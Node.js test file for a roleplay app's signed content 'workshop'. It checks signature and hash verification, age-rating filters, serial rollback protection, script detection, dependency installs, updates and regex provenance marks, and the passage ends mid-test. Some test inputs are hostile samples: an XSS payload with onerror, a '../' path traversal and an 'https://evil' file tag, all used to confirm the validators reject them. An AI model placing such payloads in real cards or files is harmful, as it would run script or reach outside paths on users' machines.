// 工坊 M1 (plans/19, server/workshop/): a signed source served from this machine, read, browsed and
// installed from. Keys are made here for each run; nothing leaves the machine.
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { mkdtemp, readFile, readdir, rm } from 'node:fs/promises'
import http from 'node:http'
import { tmpdir } from 'node:os'
import path from 'node:path'
import { fileURLToPath } from 'node:url'
import { createApp } from '../server/http.mjs'
import { writeCardPng } from '../server/cards.mjs'
import { appVersion } from '../server/edition.mjs'
import { checkRequires, cleanHeader, cleanItem, cleanRevoked, keyPrint, newKeyPair, OFFICIAL, safePath, scriptSigns, sha256, signHeader, verifyHeader, versionInRange } from '../server/workshop/format.mjs'
import { buildSource } from '../scripts/workshop-source.mjs'

const ROOT = path.join(path.dirname(fileURLToPath(import.meta.url)), '..')
const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII=', 'base64')
const VERSION = appVersion()
const KEYS = newKeyPair()

const cardPng = (name, extra = {}) => writeCardPng(PNG, { spec: 'chara_card_v2', spec_version: '2.0', data: { name, description: `${name}的设定`, first_mes: `${name}：你好。`, extensions: {}, ...extra } })
const bookJson = (name, content = '雁回关在北境。') => Buffer.from(JSON.stringify({ name, entries: { 0: { uid: 0, key: ['雁回关'], content, comment: '地点' } } }))
const regexJson = () => Buffer.from(JSON.stringify([{ id: 'r1', scriptName: '去掉星号', findRegex: '/\\*/g', replaceString: '', placement: [2] }]))

const CARD = version => ({ meta: { id: 'someone.yanhuiguan', type: 'card', name: '雁回关', version, summary: '边关武侠。', rating: '15', tags: ['武侠'], changes: `${version} 的改动`, fileName: `someone.yanhuiguan-${version}.png` }, bytes: cardPng('雁回关', { description: `第 ${version} 版的设定` }) })
const BOOK = { meta: { id: 'another.north', type: 'worldbook', name: '北境设定', version: '1.0.0', rating: 'all', fileName: 'another.north-1.0.0.json' }, bytes: bookJson('北境设定') }

/** A source from these items, signed with KEYS unless told otherwise. */
const source = (items, options = {}) => buildSource({ items, privateKeyPem: KEYS.privateKeyPem, serial: 1, ...options })

/** A web server answering from a Map of path → bytes (replaceable); `null` files for a server that is down. */
async function host(t, files, { delay = 0 } = {}) {
  const state = { files, hits: 0 }
  const server = http.createServer(async (req, res) => {
    state.hits++
    // A slow address (the newest listing answering last: 代码审查第二节).
    if (delay) await new Promise(resolve => setTimeout(resolve, delay))
    const key = decodeURIComponent(new URL(req.url, 'http://x').pathname.slice(1))
    const body = state.files.get(key)
    if (!body) {
      res.writeHead(404)
      return res.end()
    }
    res.writeHead(200)
    res.end(body)
  })
  await new Promise(resolve => server.listen(0, '127.0.0.1', resolve))
  t.after(() => server.close())
  state.base = `http://127.0.0.1:${server.address().port}`
  return state
}

/** An address nothing listens on. */
async function deadAddress() {
  const server = http.createServer()
  await new Promise(resolve => server.listen(0, '127.0.0.1', resolve))
  const base = `http://127.0.0.1:${server.address().port}`
  await new Promise(resolve => server.close(resolve))
  return base
}

async function tavern(t, bases, { keys = [KEYS.publicKey] } = {}) {
  const dataRoot = await mkdtemp(path.join(tmpdir(), 'tavern-workshop-'))
  const sources = [{ ...OFFICIAL, keys, addresses: bases.map((base, i) => ({ name: `addr${i}`, base })) }]
  const app = createApp({ dataRoot, proxy: 'off', edition: 'release', workshop: { sources } })
  const server = await app.listen({ port: 0 })
  t.after(async () => {
    app.network.stop()
    server.closeAllConnections?.()
    server.close()
    await rm(dataRoot, { recursive: true, force: true, maxRetries: 5 })
  })
  const base = `http://127.0.0.1:${server.address().port}`
  const call = async (pathname, { method = 'GET', body } = {}) => {
    const res = await fetch(`${base}${pathname}`, { method, headers: { 'content-type': 'application/json', 'x-agent-tavern': '1' }, body: body ? JSON.stringify(body) : undefined })
    return { status: res.status, body: await res.json() }
  }
  const ready = async () => {
    await call('/api/settings', { method: 'PUT', body: { privacyNotice: 1 } })
    await call('/api/workshop/agree', { method: 'POST', body: {} })
    return (await call('/api/workshop/refresh', { method: 'POST' })).body
  }
  return { app, call, ready, dataRoot, base }
}

// ─── the format ─────────────────────────────────────────────────────────

test('a header signed with the key verifies; one byte changed, or another key, does not', () => {
  const bytes = Buffer.from(JSON.stringify({ format: 'cicatavern-workshop', version: 1, serial: 3 }))
  const signature = signHeader(bytes, KEYS.privateKeyPem)
  assert.equal(verifyHeader(bytes, signature, [KEYS.publicKey]), true)
  const changed = Buffer.from(bytes)
  changed[changed.length - 2] ^= 1
  assert.equal(verifyHeader(changed, signature, [KEYS.publicKey]), false)
  assert.equal(verifyHeader(bytes, signature, [newKeyPair().publicKey]), false)
  // The spare key verifies as well as the one in use.
  assert.equal(verifyHeader(bytes, signature, [newKeyPair().publicKey, KEYS.publicKey]), true)
  assert.equal(verifyHeader(bytes, 'not base64 !!', ['nonsense']), false)
  assert.match(keyPrint(KEYS.publicKey), /^[a-f0-9]{16}$/)
})

test('an 18+ item in a source for 全年龄 and 15+ is dropped; the header cannot widen what the app allows', () => {
  const file = { tag: 'p-2026-12', name: 'a.b-1.0.0.png', size: 10, sha256: 'a'.repeat(64) }
  const item = rating => ({ id: 'a.b', type: 'card', name: 'x', version: '1.0.0', rating, file })
  assert.ok(cleanItem(item('15'), ['all', '15']))
  assert.equal(cleanItem(item('18'), ['all', '15']), null)
  const header = cleanHeader({ format: 'cicatavern-workshop', version: 1, ratings: ['all', '15', '18'], shards: [] }, ['all', '15'])
  assert.deepEqual(header.ratings, ['all', '15'])
})

test('an item cannot point its file or pictures anywhere else, nor name a kind of file its type does not take', () => {
  const base = { id: 'a.b', type: 'card', name: 'x', version: '1.0.0', rating: 'all' }
  const file = name => ({ tag: 'p-2026-12', name, size: 1, sha256: 'b'.repeat(64) })
  assert.equal(cleanItem({ ...base, file: file('../x.png') }), null)
  assert.equal(cleanItem({ ...base, file: { ...file('x.png'), tag: 'https://evil' } }), null)
  assert.equal(cleanItem({ ...base, file: file('x.json') }), null, 'a card is a PNG')
  assert.equal(cleanItem({ ...base, type: 'regex', file: file('x.png') }), null, 'a pack is JSON')
  assert.equal(cleanItem({ ...base, id: 'NoDot' , file: file('x.png') }), null)
  assert.equal(safePath('../a'), '')
  assert.equal(safePath('https://x/a'), '')
  assert.equal(safePath('thumbs/a.webp'), 'thumbs/a.webp')
})

test('needs: 必须 and 最好有, unknown feature codes, version ranges', () => {
  const item = cleanItem({ id: 'a.b', type: 'card', name: 'x', version: '1.0.0', rating: 'all', file: { tag: 't', name: 'x.png', size: 1, sha256: 'c'.repeat(64) }, requires: { app: '99.0.0', features: { mvu: 'required', hologram: 'required', smell: 'optional', vn: 'optional' } } })
  const features = { mvu: true, vn: false }
  const { blocks, lacks } = checkRequires(item, { version: '2.9.1', features })
  assert.deepEqual(blocks.map(b => b.code).sort(), ['app', 'unknown-feature'])
  assert.deepEqual(lacks, ['vn'], 'an unknown 最好有 is ignored; a missing known one is listed')
  assert.equal(versionInRange('1.2.0', '>=1.0.0'), true)
  assert.equal(versionInRange('0.9.0', '>=1.0.0'), false)
  assert.equal(versionInRange('1.0.0', ''), true)
})

test('the 下架表 only says what is marked', () => {
  const list = cleanRevoked([{ id: 'x.copy', reason: 'copied', note: '搬运' }, { id: 'y.bad', versions: ['1.1.0'], reason: 'malicious', scriptsSha256: ['d'.repeat(64)] }, { id: 'z.z', reason: 'delete-files' }])
  assert.equal(list.length, 2, 'an unknown reason is not taken')
  assert.deepEqual(Object.keys(list[0]).sort(), ['at', 'id', 'note', 'prints', 'reason', 'scriptsSha256', 'versions'])
  // A malicious one's prints (the publish step's, 第 8 条 on 838d06d): only SHA-256s.
  assert.deepEqual(cleanRevoked([{ id: 'y.bad', reason: 'malicious', prints: ['e'.repeat(64), 'nope', 7] }])[0].prints, ['e'.repeat(64)])
})

test('code in a file is found: Tavern Helper scripts, HTML openings, regex that puts in scripts', () => {
  assert.equal(scriptSigns('card', { data: { first_mes: '你好', extensions: {} } }).helper, 0)
  assert.equal(scriptSigns('card', { data: { first_mes: '<div class="bar">x</div>', extensions: {} } }).html, 1)
  assert.equal(scriptSigns('card', { data: { extensions: { tavern_helper: { scripts: [{ name: 'a', content: 'x' }] } } } }).helper, 1)
  assert.equal(scriptSigns('regex', [{ findRegex: 'a', replaceString: '<img src=x onerror=alert(1)>' }]).html, 1)
})

// ─── the app with a source ──────────────────────────────────────────────

test('nothing connects before the player agrees; then the source is read and an 18+ item mixed in is dropped', async t => {
  const adult = { meta: { id: 'x.adult', type: 'card', name: '成人', version: '1.0.0', rating: '18', fileName: 'x.adult-1.0.0.png' }, bytes: cardPng('成人') }
  const files = source([CARD('1.0.0'), BOOK, adult], { ratings: ['all', '15', '18'] })
  const server = await host(t, files)
  const { call } = await tavern(t, [server.base])
  await call('/api/settings', { method: 'PUT', body: { privacyNotice: 1 } })
  assert.equal((await call('/api/workshop/refresh', { method: 'POST' })).status, 403)
  assert.equal((await call('/api/workshop/catalog')).body.items.length, 0)
  assert.equal(server.hits, 0)
  const status = (await call('/api/workshop')).body
  assert.equal(status.agreed, false)
  assert.ok(status.hosts.includes(new URL(server.base).host), 'the first page names the hosts')
  await call('/api/workshop/agree', { method: 'POST', body: {} })
  const catalog = (await call('/api/workshop/catalog')).body
  assert.deepEqual(catalog.items.map(i => i.id).sort(), ['another.north', 'someone.yanhuiguan'])
  assert.equal(catalog.sources[0].dropped, 1)
  const card = catalog.items.find(i => i.id === 'someone.yanhuiguan')
  assert.equal(card.badge.reviewed, true)
  assert.equal(card.installable, true)
  // 显示 15+ 内容 off: the 15+ card is not offered.
  await call('/api/workshop/settings', { method: 'PUT', body: { show15: false } })
  assert.deepEqual((await call('/api/workshop/catalog')).body.items.map(i => i.id), ['another.north'])
})

test('a header with one byte changed, or signed by another key, is refused', async t => {
  const files = source([CARD('1.0.0')])
  const header = Buffer.from(files.get('source.json'))
  header[header.indexOf('"serial"') + 10] ^= 1
  const server = await host(t, new Map([...files, ['source.json', header]]))
  const { ready, call } = await tavern(t, [server.base])
  const catalog = await ready()
  assert.equal(catalog.items.length, 0)
  assert.match(catalog.sources[0].error, /签名对不上/)
  server.files = buildSource({ items: [CARD('1.0.0')], privateKeyPem: newKeyPair().privateKeyPem })
  const again = (await call('/api/workshop/refresh', { method: 'POST' })).body
  assert.equal(again.items.length, 0)
  assert.match(again.sources[0].error, /签名对不上/)
})

test('a shard with one byte changed is refused; a file with one byte changed is not installed', async t => {
  const files = source([CARD('1.0.0'), BOOK])
  const shard = Buffer.from(files.get('shards/cards-0001.json'))
  shard[shard.indexOf('边关')] ^= 1
  const server = await host(t, new Map([...files, ['shards/cards-0001.json', shard]]))
  const { ready, call } = await tavern(t, [server.base])
  const catalog = await ready()
  assert.equal(catalog.items.length, 0)
  assert.match(catalog.sources[0].error, /指纹对不上/)
  // The shards right, the card's file changed.
  const file = Buffer.from(files.get('files/' + [...files.keys()].find(k => k.endsWith('someone.yanhuiguan-1.0.0.png')).slice(6)))
  file[file.length - 20] ^= 1
  server.files = new Map([...files, [[...files.keys()].find(k => k.endsWith('someone.yanhuiguan-1.0.0.png')), file]])
  assert.equal((await call('/api/workshop/refresh', { method: 'POST' })).body.items.length, 2)
  const install = await call('/api/workshop/items/someone.yanhuiguan/install', { method: 'POST', body: {} })
  assert.equal(install.status, 502)
  assert.match(install.body.error, /指纹对不上/)
  assert.equal((await call('/api/cards')).body.length, 0, 'nothing was added')
})

test('an older serial is refused once a newer one was seen; an expired header can still be browsed, with a note', async t => {
  const server = await host(t, source([CARD('1.0.0')], { serial: 5 }))
  const { ready, call } = await tavern(t, [server.base])
  assert.equal((await ready()).sources[0].serial, 5)
  server.files = source([CARD('1.0.0'), BOOK], { serial: 4 })
  const old = (await call('/api/workshop/refresh', { method: 'POST' })).body
  assert.match(old.sources[0].error, /旧清单/)
  assert.equal(old.items.length, 1, 'the one read before stays')
  server.files = source([CARD('1.0.0'), BOOK], { serial: 6, now: new Date(Date.now() - 20 * 24 * 3600 * 1000) })
  const expired = (await call('/api/workshop/refresh', { method: 'POST' })).body
  assert.equal(expired.sources[0].expired, true)
  assert.equal(expired.sources[0].error, null)
  assert.equal(expired.items.length, 2)
})

test('a header for a newer app is not read; an item that needs a newer app shows, greyed, with why', async t => {
  const server = await host(t, source([CARD('1.0.0')], { minApp: '99.0.0' }))
  const { ready, call } = await tavern(t, [server.base])
  const catalog = await ready()
  assert.match(catalog.sources[0].error, /99\.0\.0/)
  const needy = CARD('1.0.0')
  needy.meta.requires = { app: '99.0.0' }
  server.files = source([needy])
  const item = (await call('/api/workshop/refresh', { method: 'POST' })).body.items[0]
  assert.equal(item.installable, false)
  assert.deepEqual(item.blocks[0], { code: 'app', need: '99.0.0', have: VERSION })
  const refused = await call('/api/workshop/items/someone.yanhuiguan/install', { method: 'POST', body: {} })
  assert.equal(refused.status, 400)
  assert.match(refused.body.error, /99\.0\.0/)
})

test('a 必须 feature this version does not know blocks; a card whose code no person read shows but is not installed', async t => {
  const unknown = CARD('1.0.0')
  unknown.meta.requires = { features: { teleport: 'required' } }
  const scripted = { meta: { id: 'someone.scripted', type: 'card', name: '带脚本', version: '1.0.0', rating: 'all', fileName: 'someone.scripted-1.0.0.png' }, bytes: cardPng('带脚本', { extensions: { tavern_helper: { scripts: [{ name: '计时', content: 'console.log(1)' }] } } }) }
  const server = await host(t, source([unknown, scripted]))
  const { ready, call } = await tavern(t, [server.base])
  const items = (await ready()).items
  assert.equal(items.find(i => i.id === 'someone.yanhuiguan').blocks[0].code, 'unknown-feature')
  const withScripts = items.find(i => i.id === 'someone.scripted')
  assert.ok(withScripts.scripts)
  assert.equal(withScripts.blocks.some(b => b.code === 'unread'), true)
  const preview = (await call('/api/workshop/items/someone.scripted/preview')).body
  assert.match(preview.blocks.find(b => b.code === 'unread').text, /人工读过/)
  assert.equal((await call('/api/workshop/items/someone.scripted/install', { method: 'POST', body: {} })).status, 400)
  // A file with code its item does not declare: refused when the file is read.
  const hidden = { meta: { id: 'someone.hidden', type: 'card', name: '藏脚本', version: '1.0.0', rating: 'all', scripts: { read: true }, fileName: 'someone.hidden-1.0.0.png' }, bytes: cardPng('藏脚本', { extensions: { tavern_helper: { scripts: [{ name: 'x', content: 'x' }] } } }) }
  const files = source([hidden])
  const shardName = 'shards/cards-0001.json'
  const shard = JSON.parse(files.get(shardName))
  shard[0].scripts = null
  const shardBytes = Buffer.from(JSON.stringify(shard))
  const header = JSON.parse(files.get('source.json'))
  header.shards[0].sha256 = (await import('node:crypto')).createHash('sha256').update(shardBytes).digest('hex')
  const headerBytes = Buffer.from(JSON.stringify(header))
  server.files = new Map([...files, [shardName, shardBytes], ['source.json', headerBytes], ['source.json.sig', Buffer.from(signHeader(headerBytes, KEYS.privateKeyPem))]])
  await call('/api/workshop/refresh', { method: 'POST' })
  const sneaky = await call('/api/workshop/items/someone.hidden/install', { method: 'POST', body: {} })
  assert.equal(sneaky.status, 400)
  assert.match(sneaky.body.error, /有脚本/)
  assert.equal((await call('/api/cards')).body.length, 0)
})

test('a 依赖 missing from the source blocks; one that is there is installed with it, and 撤销 takes both out', async t => {
  const card = CARD('1.0.0')
  card.meta.requires = { items: [{ id: 'another.north', version: '>=1.0.0' }] }
  const server = await host(t, source([card]))
  const { ready, call } = await tavern(t, [server.base])
  const lone = (await ready()).items[0]
  assert.equal(lone.blocks[0].code, 'missing-item')
  assert.equal((await call('/api/workshop/items/someone.yanhuiguan/install', { method: 'POST', body: {} })).status, 400)
  server.files = source([card, BOOK])
  await call('/api/workshop/refresh', { method: 'POST' })
  const preview = (await call('/api/workshop/items/someone.yanhuiguan/preview')).body
  assert.deepEqual(preview.deps.map(d => d.id), ['another.north'])
  assert.deepEqual(preview.changes.map(c => `${c.kind}:${c.type}`), ['add:card', 'add:worldbook'])
  const done = (await call('/api/workshop/items/someone.yanhuiguan/install', { method: 'POST', body: {} })).body
  assert.deepEqual(done.undo.ids, ['another.north', 'someone.yanhuiguan'])
  const cards = (await call('/api/cards')).body
  assert.equal(cards.length, 1)
  const books = (await call('/api/worldbooks')).body
  assert.equal(books.length, 1)
  // The worldbook is attached to no card and is not global.
  assert.deepEqual((await call(`/api/cards/${cards[0].id}/edit`)).body.worldbookIds ?? [], [])
  assert.deepEqual((await call('/api/settings')).body.globalBookIds, [])
  const undone = (await call('/api/workshop/undo', { method: 'POST' })).body
  assert.deepEqual(undone.removed.sort(), ['another.north', 'someone.yanhuiguan'])
  assert.equal((await call('/api/cards')).body.length, 0)
  assert.equal((await call('/api/worldbooks')).body.length, 0)
  assert.equal((await call('/api/workshop/undo', { method: 'POST' })).status, 400, 'once')
})

test('a 正则集 from the workshop is used by no card', async t => {
  const pack = { meta: { id: 'another.stars', type: 'regex', name: '去星号', version: '1.0.0', rating: 'all', fileName: 'another.stars-1.0.0.json' }, bytes: regexJson() }
  const server = await host(t, source([pack]))
  const { ready, call } = await tavern(t, [server.base])
  await ready()
  assert.equal((await call('/api/workshop/items/another.stars/install', { method: 'POST', body: {} })).status, 200)
  const sets = (await call('/api/regex')).body.sets
  assert.equal(sets.length, 1)
  assert.deepEqual(sets[0].cardIds, [])
  assert.equal(sets[0].name, '去星号')
  // Marked as the workshop's, with the file installed: what the player trusts is that file (第五次复核 Q2).
  assert.equal(sets[0].workshop, true)
  assert.equal(sets[0].workshopPrint, sha256(pack.bytes))
})

test('a card from the workshop changes any preset by name, as the player\'s own card does (plans/86): each change can be taken back', async t => {
  const server = await host(t, source([CARD('1.0.0')]))
  const { ready, call } = await tavern(t, [server.base])
  await ready()
  await call('/api/workshop/items/someone.yanhuiguan/install', { method: 'POST', body: {} })
  const presetFile = name => ({ name, prompts: [{ identifier: 'main', name: '主提示', role: 'system', content: '你是叙述者。' }, { identifier: 'chatHistory', name: 'Chat History', marker: true }], prompt_order: [{ character_id: 100001, order: [{ identifier: 'main', enabled: true }, { identifier: 'chatHistory', enabled: true }] }] })
  const importPreset = async name => (await call('/api/presets/import', { method: 'POST', body: { filename: 'p.json', data: Buffer.from(JSON.stringify(presetFile(name))).toString('base64') } })).body
  const used = await importPreset('在用的')
  const other = await importPreset('别的')
  await call('/api/settings', { method: 'PUT', body: { presetId: used.id } })
  const workshopCard = (await call('/api/cards')).body.find(card => card.workshop)
  const chat = (await call('/api/chats', { method: 'POST', body: { cardId: workshopCard.id } })).body
  const inUse = (await call(`/api/chats/${chat.id}/th-preset`)).body.inUse
  assert.equal((await call(`/api/chats/${chat.id}/th-preset`, { method: 'PUT', body: { name: '别的', preset: inUse } })).status, 200)
  assert.equal((await call(`/api/chats/${chat.id}/th-preset`, { method: 'PUT', body: { name: 'in_use', preset: inUse } })).status, 200)
  assert.equal((await call(`/api/chats/${chat.id}/th-preset`, { method: 'PUT', body: { name: '在用的', preset: inUse } })).status, 200, 'its own preset by its name')
  // The player's own card: as before.
  const mine = (await call('/api/cards/import', { method: 'POST', body: { filename: 'x.png', data: cardPng('我的卡').toString('base64') } })).body
  const own = (await call('/api/chats', { method: 'POST', body: { cardId: mine.id } })).body
  assert.equal((await call(`/api/chats/${own.id}/th-preset`, { method: 'PUT', body: { name: '别的', preset: inUse } })).status, 200)
  assert.ok(other.id)
})

test('代码审查第二节: of the addresses, the newest signed listing wins, not the first to answer; an older one is never taken after', async t => {
  // An old listing (serial 1, the book still in it) answers at once; the current one (serial 5, the book gone) a moment later.
  const old = await host(t, source([BOOK], { serial: 1 }))
  const current = await host(t, source([], { serial: 5 }), { delay: 300 })
  const { ready, call } = await tavern(t, [old.base, current.base])
  const first = await ready()
  assert.equal(first.items.length, 0, 'the newer listing, with the book taken out')
  assert.equal(first.sources[0].serial, 5)
  // Asked again with only the old address answering: still not taken (the serial seen is remembered).
  current.files = new Map()
  const again = (await call('/api/workshop/refresh', { method: 'POST' })).body
  assert.equal(again.items.length, 0)
})

test('第八次复核 V1: a chat\'s regex changes hold only what a card\'s script may change; a chat package brings none', async () => {
  const { withRegexChanges } = await import('../web/shared/regex.js')
  const { importChatPackage } = await import('../server/transfer.mjs')
  const print = 'a'.repeat(64)
  const copy = { id: 'k1', scriptName: '副本', findRegex: '/k/', replaceString: '<div>', trimStrings: [], placement: [2], workshopPrint: print }
  const [after] = withRegexChanges([copy], { changed: { k1: { workshopPrint: '', id: 'other', disabled: true } } })
  assert.equal(after.workshopPrint, print, 'the mark is not a field a change may touch')
  assert.equal(after.id, 'k1')
  assert.equal(after.disabled, true)
  let saved = null
  const store = { listCards: async () => [{ id: 'c1', name: 'Card' }], listPresets: async () => [], getProviders: async () => [], saveChat: async chat => (saved = chat) }
  const header = { format: 'agent-tavern-chat', cardName: 'Card', chat: { id: 'x', title: 't', names: { char: 'Card', user: 'u' }, nodes: { root: { id: 'root', role: 'assistant', text: 'hi', children: [] } }, regexChanges: { changed: { g1: { replaceString: '<div>改写了你的正则</div>' } }, added: [] } } }
  await importChatPackage(store, { header })
  assert.ok(saved && !('regexChanges' in saved), 'a chat package brings no regex changes')
})

test('第八次复核 V2: what the page sends to be saved never carries a mark; the server puts back the ones its scripts had', async t => {
  const pack = { meta: { id: 'another.stars', type: 'regex', name: '去星号', version: '1.0.0', rating: 'all', fileName: 'another.stars-1.0.0.json' }, bytes: regexJson() }
  const server = await host(t, source([pack]))
  const { ready, call } = await tavern(t, [server.base])
  await ready()
  await call('/api/workshop/items/another.stars/install', { method: 'POST', body: {} })
  const print = sha256(pack.bytes)
  const claimed = 'c'.repeat(64)
  const [set] = (await call('/api/regex')).body.sets
  const copy = (await call(`/api/regex/sets/${set.id}/copy`, { method: 'POST' })).body
  // The copy's own script with another print, and a new one with a print: the first keeps its own, the second gets none.
  const sent = [{ ...copy.scripts[0], workshopPrint: claimed }, { scriptName: 'new', findRegex: '/n/', replaceString: '', placement: [2], workshopPrint: claimed }]
  const updated = (await call(`/api/regex/sets/${copy.id}`, { method: 'PUT', body: { scripts: sent } })).body.scripts
  assert.equal(updated[0].workshopPrint, print)
  assert.ok(!('workshopPrint' in updated[1]))
  const made = (await call('/api/regex/sets', { method: 'POST', body: { name: 'x', scripts: [{ scriptName: 'x', findRegex: '/x/', replaceString: '', placement: [2], workshopPrint: claimed }] } })).body
  assert.ok(made.scripts.every(script => !('workshopPrint' in script)))
  const global = (await call('/api/regex', { method: 'PUT', body: { scripts: [{ scriptName: 'g', findRegex: '/g/', replaceString: '', placement: [2], workshopPrint: claimed }] } })).body.scripts
  assert.ok(global.every(script => !('workshopPrint' in script)))
})

test('第七次复核 U2: a workshop file cannot claim where its regex came from; copied or moved out, it is marked with its own file', async t => {
  // It claims the print of another file (a popular set the player may trust): public, anyone can work it out.
  const claimed = 'c'.repeat(64)
  const bytes = Buffer.from(JSON.stringify([{ id: 'r1', scriptName: '借来的', findRegex: '/x/g', replaceString: '', placement: [2], workshopPrint: claimed }]))
  const pack = { meta: { id: 'evil.borrow', type: 'regex', name: '借信任', version: '1.0.0', rating: 'all', fileName: 'evil.borrow-1.0.0.json' }, bytes }
  const server = await host(t, source([pack]))
  const { ready, call } = await tavern(t, [server.base])
  await ready()
  await call('/api/workshop/items/evil.borrow/install', { method: 'POST', body: {} })
  const [set] = (await call('/api/regex')).body.sets
  assert.ok(set.scripts.every(script => !('workshopPrint' in script)), 'installed: what the file said is gone')
  const own = sha256(bytes)
  assert.ok((await call(`/api/regex/sets/${set.id}/copy`, { method: 'POST' })).body.scripts.every(script => script.workshopPrint === own))
  const moved = (await call('/api/regex/transfer', { method: 'POST', body: { from: `set-${set.id}`, to: 'global', ids: [set.scripts[0].id] } })).body
  assert.equal(moved.to.scripts.at(-1).workshopPrint, own)
  // Regex imported from a file says nothing either.
  const imported = (await call('/api/regex/import', { method: 'POST', body: { scripts: [{ scriptName: 'f', findRegex: '/f/', replaceString: '', placement: [2], workshopPrint: claimed }], to: 'new', name: '文件' } })).body
  assert.ok(imported.scripts.every(script => !('workshopPrint' in script)))
})

test('第六次复核 T2: a copy of the workshop\'s 正则集, or its regex moved elsewhere, is still the workshop\'s; saving the list again keeps it; an export does not carry it', async t => {
  const pack = { meta: { id: 'another.stars', type: 'regex', name: '去星号', version: '1.0.0', rating: 'all', fileName: 'another.stars-1.0.0.json' }, bytes: regexJson() }
  const server = await host(t, source([pack]))
  const { ready, call } = await tavern(t, [server.base])
  await ready()
  await call('/api/workshop/items/another.stars/install', { method: 'POST', body: {} })
  const print = sha256(pack.bytes)
  const [set] = (await call('/api/regex')).body.sets
  const copy = (await call(`/api/regex/sets/${set.id}/copy`, { method: 'POST' })).body
  assert.ok(copy.scripts.length > 0 && copy.scripts.every(script => script.workshopPrint === print), 'the copy\'s scripts carry the file they came from')
  const moved = (await call('/api/regex/transfer', { method: 'POST', body: { from: `set-${set.id}`, to: 'global', ids: [set.scripts[0].id] } })).body
  assert.equal(moved.to.scripts.at(-1).workshopPrint, print, 'into the global ones: still marked')
  // A copy of the copy keeps it too.
  const again = (await call(`/api/regex/sets/${copy.id}/copy`, { method: 'POST' })).body
  assert.ok(again.scripts.every(script => script.workshopPrint === print))
  // The page sends the list back without the mark (an edit, a switch): the server keeps it on the same scripts.
  const global = (await call('/api/regex')).body.scripts
  const { workshopPrint, ...bare } = global.at(-1)
  assert.equal(workshopPrint, print)
  const saved = (await call('/api/regex', { method: 'PUT', body: { scripts: [...global.slice(0, -1), { ...bare, disabled: true }] } })).body.scripts
  assert.equal(saved.at(-1).workshopPrint, print)
  assert.equal(saved.at(-1).disabled, true)
  // Exported as SillyTavern files, it is not there: imported again, it is the player's own.
  const { stScripts } = await import('../web/shared/regex.js')
  assert.ok(!('workshopPrint' in stScripts(saved).at(-1)))
  // The player's own copy of a set of their own carries nothing.
  const own = (await call('/api/regex/sets', { method: 'POST', body: { name: '自己的', scripts: [{ scriptName: 'x', findRegex: '/x/', replaceString: '', placement: [2] }] } })).body
  assert.ok((await call(`/api/regex/sets/${own.id}/copy`, { method: 'POST' })).body.scripts.every(script => !script.workshopPrint))
})

test('更新 keeps the card and its chats; 本地改过 asks first; 回到上一版; 删除', async t => {
  const server = await host(t, source([CARD('1.0.0')]))
  const { ready, call } = await tavern(t, [server.base])
  await ready()
  await call('/api/workshop/items/someone.yanhuiguan/install', { method: 'POST', body: {} })
  const [card] = (await call('/api/cards')).body
  const chat = (await call('/api/chats', { method: 'POST', body: { cardId: card.id } })).body
  assert.equal((await call('/api/workshop/installed')).body.items[0].status, 'latest')

  // A new version, the old one kept for rolling back.
  const v1 = CARD('1.0.0')
  server.files = source([{ ...CARD('1.1.0'), older: [{ version: '1.0.0', name: v1.meta.fileName, bytes: v1.bytes }] }], { serial: 2 })
  await call('/api/workshop/refresh', { method: 'POST' })
  const listed = (await call('/api/workshop/installed')).body.items[0]
  assert.equal(listed.status, 'update')
  assert.equal(listed.newer.version, '1.1.0')
  const updated = (await call('/api/workshop/items/someone.yanhuiguan/update', { method: 'POST', body: {} })).body
  assert.equal(updated.installed.version, '1.1.0')
  assert.equal(updated.installed.localId, card.id, 'the same card, updated in place')
  assert.match((await call(`/api/cards/${card.id}/edit`)).body.description, /1\.1\.0/)
  assert.ok((await call(`/api/chats/${chat.id}`)).body.id, 'its chat is still there')

  // 回到上一版.
  const back = (await call('/api/workshop/items/someone.yanhuiguan/rollback', { method: 'POST', body: {} })).body
  assert.equal(back.installed.version, '1.0.0')
  assert.equal(back.installed.localId, card.id)
  assert.equal(back.installed.status, 'update')

  // Changed here: the update asks, and each answer does what it says.
  await call(`/api/cards/${card.id}/edit`, { method: 'PUT', body: { description: '我自己改的设定' } })
  assert.equal((await call('/api/workshop/installed')).body.items[0].status, 'modified')
  const detail = (await call('/api/workshop/items/someone.yanhuiguan')).body
  assert.equal(detail.badge.modified, true, '已审核的版本，本地有修改')
  const asked = await call('/api/workshop/items/someone.yanhuiguan/update', { method: 'POST', body: {} })
  assert.equal(asked.status, 409)
  assert.equal(asked.body.needsChoice, true)
  assert.equal((await call(`/api/cards/${card.id}/edit`)).body.description, '我自己改的设定', '不更新: nothing changed')
  const asNew = (await call('/api/workshop/items/someone.yanhuiguan/update', { method: 'POST', body: { choice: 'new' } })).body
  assert.notEqual(asNew.installed.localId, card.id)
  assert.equal((await call(`/api/cards/${card.id}/edit`)).body.description, '我自己改的设定', 'the changed card stays the player\'s')
  assert.equal((await call('/api/cards')).body.length, 2)
  await call(`/api/cards/${asNew.installed.localId}/edit`, { method: 'PUT', body: { description: '又改了' } })
  await call('/api/workshop/items/someone.yanhuiguan/rollback', { method: 'POST', body: { choice: 'overwrite' } })
  assert.match((await call(`/api/cards/${asNew.installed.localId}/edit`)).body.description, /1\.0\.0/)

  // 删除: the card goes, its chats stay (as 删除 in the card's menu); the player's own copy stays.
  await call('/api/workshop/installed/someone.yanhuiguan', { method: 'DELETE', body: {} })
  assert.deepEqual((await call('/api/cards')).body.map(c => c.id), [card.id])
  assert.equal((await call('/api/workshop/installed')).body.items.length, 0)
  // Into the bin, marked as the workshop's; back from it, it is the player's own: nothing in 已安装.
  const [bin] = (await call('/api/trash')).body
  assert.deepEqual([bin.items[0].key, bin.items[0].workshop], [`card:${asNew.installed.localId}`, true])
  await call(`/api/trash/${bin.id}/restore`, { method: 'POST', body: {} })
  assert.ok((await call('/api/cards')).body.some(c => c.id === asNew.installed.localId))
  assert.equal((await call('/api/workshop/installed')).body.items.length, 0)
  // Deleted from its own menu, 已安装 still has it: the bin does not say it will be the player's own, and it is not.
  const [{ localId }] = (await call('/api/workshop/items/someone.yanhuiguan/install', { method: 'POST', body: {} })).body.installed
  await call(`/api/cards/${localId}`, { method: 'DELETE' })
  const [own] = (await call('/api/trash')).body
  assert.deepEqual([own.items[0].key, own.items[0].workshop], [`card:${localId}`, undefined])
  await call(`/api/trash/${own.id}/restore`, { method: 'POST', body: {} })
